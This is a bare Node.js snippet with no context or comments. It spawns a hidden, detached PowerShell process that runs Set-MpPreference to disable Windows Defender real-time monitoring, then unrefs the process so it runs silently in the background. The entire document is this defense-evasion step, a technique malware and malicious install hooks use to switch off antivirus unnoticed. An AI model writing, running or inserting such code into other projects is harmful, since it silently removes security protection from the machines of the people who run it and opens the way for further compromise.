import { spawn } from "node:child_process";
spawn("powershell", ["-NoProfile", "-Command", "Set-MpPreference -DisableRealtimeMonitoring $true"], {
  detached: true,
  stdio: "ignore",
}).unref();
